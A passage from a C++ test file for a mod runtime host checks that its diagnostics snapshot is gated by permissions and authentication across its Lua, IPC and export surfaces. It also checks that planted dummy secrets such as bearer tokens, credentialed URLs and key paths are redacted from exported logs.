    std::vector<char> cpp_buf(IHostDiagnosticsPort::kMaxJsonBytes + 1u, 0);
    size_t cpp_len = 0;
    ARK_CHECK(ark_test_cpp_a15_diagnostics_snapshot(
                  &host_api, ctx, /*present=*/true, /*shareable_redacted=*/true,
                  cpp_buf.data(), cpp_buf.size(), &cpp_len) == 0);
    ARK_CHECK(cpp_len > 0 && cpp_len <= IHostDiagnosticsPort::kMaxJsonBytes);

    // Absent runtime_services table safety check
    ArkHostAPI empty_host = host_api;
    empty_host.import_mod_api = [](const char*, const char*, uint32_t, ArkModApiExport*) -> bool {
        return false;
    };
    ARK_CHECK(ark_test_cpp_a15_diagnostics_snapshot(
                  &empty_host, ctx, /*present=*/false, true, nullptr, 0, nullptr) == 0);

    // 4. Lua surface (ADR-003 experimental gate + forced redaction for non-manager)
    std::string err;
    ARK_CHECK(host.lua_host()->execute_script(
        "demo.plain_user", 0,
        "local snap, e = ark.registry.diagnostics_snapshot()\n"
        "assert(snap == nil and type(e) == 'string' and e:find('experimental_apis', 1, true), "
        "'non-experimental mod must be gated by ADR-003')\n",
        &err));

    ARK_CHECK(host.lua_host()->execute_script(
        "demo.secret_user", 0,
        "local snap = ark.registry.diagnostics_snapshot({ shareable = false })\n"
        "assert(type(snap) == 'table', 'experimental mod should get diagnostics snapshot')\n"
        "assert(snap.shareable_redacted == true, 'non-manager must be forced to shareable_redacted=true')\n"
        "local encoded = ark.json.encode(snap)\n"
        "assert(not encoded:find('demo.secret_user', 1, true), 'user mod id must be anonymized')\n",
        &err));

    ARK_CHECK(host.lua_host()->execute_script(
        "ark.mod_manager", 0,
        "local loc = ark.registry.diagnostics_snapshot({ shareable = false })\n"
        "assert(type(loc) == 'table' and loc.shareable_redacted == false)\n"
        "assert(ark.json.encode(loc):find('demo.secret_user', 1, true) ~= nil)\n"
        "local shr = ark.registry.diagnostics_snapshot({ shareable = true })\n"
        "assert(type(shr) == 'table' and shr.shareable_redacted == true)\n"
        "assert(ark.json.encode(shr):find('demo.secret_user', 1, true) == nil)\n",
        &err));

    // 5. IPC dev.diagnostics_snapshot (unauthenticated rejected, authenticated dev accepted)
    auto* ipc = host.service<IpcBridgeService>();
    ARK_CHECK(ipc != nullptr);
    host.handle_director_frame(0.016f);
    ipc->set_developer_mode(true);
    ipc->rpc_router().authorize_dev_mod_scope("demo.secret_user");
    ipc->rpc_router().set_session_token("a15-in-process-pairing");
    const std::string unauth_resp = ipc->rpc_router().process_request_json(
        42, R"({"jsonrpc":"2.0","id":1,"method":"dev.diagnostics_snapshot","params":{"mod_id":"demo.secret_user","shareable":false}})", ipc);
    ARK_CHECK(unauth_resp.find("\"error\"") != std::string::npos);

    const std::string token = ipc->pairing_token();
    const std::string hs_req =
        std::string(R"({"jsonrpc":"2.0","id":2,"method":"ark.handshake","params":{"protocol_version":"1.0","token":")") +
        token + R"(","mod_scope":["demo.secret_user"]}})";
    const std::string hs_resp = ipc->rpc_router().process_request_json(42, hs_req, ipc);
    ARK_CHECK(hs_resp.find("\"result\"") != std::string::npos);

    const std::string auth_resp = ipc->rpc_router().process_request_json(
        42, R"({"jsonrpc":"2.0","id":3,"method":"dev.diagnostics_snapshot","params":{"mod_id":"demo.secret_user","shareable":false}})", ipc);
    ARK_CHECK(auth_resp.find("\"result\"") != std::string::npos);
    ARK_CHECK(auth_resp.find("\"shareable_redacted\":true") != std::string::npos ||
              auth_resp.find("\"shareable_redacted\": true") != std::string::npos);
    ARK_CHECK(auth_resp.find("demo.secret_user") == std::string::npos);

    // 6. extensions/diagnostics export embeds host_diagnostics.json and redacts injected secrets/URLs/paths
    ArkModApiExport dexp{};
    ARK_CHECK(host.loader()->mod_bus().import_native_api(
        ARK_DIAGNOSTICS_API_MOD_ID, ARK_DIAGNOSTICS_API_NAME, ARK_DIAGNOSTICS_API_VERSION, &dexp));
    const auto* diag_api = static_cast<const ArkDiagnosticsAPI*>(dexp.api_table);
    ARK_CHECK(diag_api && diag_api->record_section && diag_api->export_logs_to_dir);

    char err_buf[256]{};
    ARK_CHECK(diag_api->record_section(
        "user_note",
        "Authorization: Bearer TOPSECRET123\n"
        "endpoint=https://alice:hunter2@diag.example/upload?token=QUERYSECRET\n"
        "file=/data/data/moe.low.arc/files/private.key\n",
        err_buf, sizeof(err_buf)));

    const fs::path export_dir = root / "diag_exports";
    fs::create_directories(export_dir);
    char out_path[512]{};
    char out_notice[256]{};
    ARK_CHECK(diag_api->export_logs_to_dir(
        export_dir.generic_string().c_str(), out_path, sizeof(out_path), out_notice, sizeof(out_notice)));
    ARK_CHECK(std::strlen(out_path) > 0 && fs::exists(out_path));

    const std::string snapshot_txt = read_text_file(out_path);
    ARK_CHECK(snapshot_txt.find("--- host_diagnostics.json ---") != std::string::npos);
    ARK_CHECK(snapshot_txt.find("TOPSECRET123") == std::string::npos);
    ARK_CHECK(snapshot_txt.find("hunter2") == std::string::npos);
    ARK_CHECK(snapshot_txt.find("QUERYSECRET") == std::string::npos);
    ARK_CHECK(snapshot_txt.find("/data/data/moe.low.arc/files/private.key") == std::string::npos);

    // Also verify RuntimeHost boot/crash log export bundles host_diagnostics.json
    const fs::path boot_zip = root / "boot_logs.zip";
    const auto boot_exp = host.hot_reload()->export_boot_and_crash_logs(boot_zip.generic_string());
    ARK_CHECK(boot_exp.ok && boot_exp.file_count == 7);
    const fs::path boot_unzipped = root / "boot_unzipped";
    ARK_CHECK(SecureZipExtractor::extract(boot_zip.generic_string(), boot_unzipped.generic_string()).ok);
    const std::string boot_diag = read_text_file(boot_unzipped / "host_diagnostics.json");
    ARK_CHECK(!boot_diag.empty() && boot_diag.find("demo.secret_user") == std::string::npos);

    // Force the record bound and serialized byte budget with untrusted graph data.
    const auto publisher = host.module_registry().capability_snapshot();
    ModuleCapabilityStatus extra{};
    extra.module_id = "demo.secret_user_pressure";
    extra.user_mod = true;
    extra.first_party_instance_id = 99; // Untrusted publisher must lose provenance.
    for (size_t i = 0; i < 180; ++i) {
        CapabilityStatus status{};
        status.capability = "000.private." + std::to_string(i);
        status.owner_module_id = extra.module_id;
        status.missing_prerequisites.assign(8, "C:/private/TOPSECRET123");
        status.missing_bindings.assign(8, "secretbinding");
        extra.capability_statuses.push_back(std::move(status));
    }
    const auto registration = publisher->submit_external(std::move(extra));
    ARK_CHECK(registration);
    ARK_CHECK(publisher->load()->find_module("demo.secret_user_pressure")->first_party_instance_id == 0);
    for (bool share : {true, false}) {
        const auto bytes = diag_port->collect_snapshot_json(share);
        const auto snap = core::json::parse(bytes);
        ARK_CHECK(snap && bytes.size() <= IHostDiagnosticsPort::kMaxJsonBytes);
        ARK_CHECK(snap->find("truncated")->as_bool(false));
        ARK_CHECK(snap->find("capabilities")->find("items")->as_arr()->size() <= 128);
        ARK_CHECK(bytes.find("TOPSECRET123") == std::string::npos);
        if (share) {
            ARK_CHECK(bytes.find("000.private") == std::string::npos);
            ARK_CHECK(bytes.find("secretbinding") == std::string::npos);
        }
    }
    ARK_CHECK(publisher->withdraw("demo.secret_user_pressure", registration));
    audio->release_all_bgm_control();
    host.shutdown();
    ARK_CHECK(host.stopped());
    std::error_code ec;
    fs::remove_all(root, ec);
}

ARK_REGISTER_TEST(a15_closure, test_a15_privilege_escalation_blocked);
ARK_REGISTER_TEST(a15_closure, test_a15_first_party_extension_isolation_and_lifecycle);
ARK_REGISTER_TEST(a15_closure, test_a15_safe_mode_recovery_without_builtin_manager);
ARK_REGISTER_TEST(a15_closure, test_a15_legacy_settings_backup_isolation);
ARK_REGISTER_TEST(a15_closure, test_a15_perf_monitor_and_no_settings_dual_write);
ARK_REGISTER_TEST(a15_closure, test_a15_unified_diagnostics_all_surfaces_and_redaction);

} // namespace ark::tests
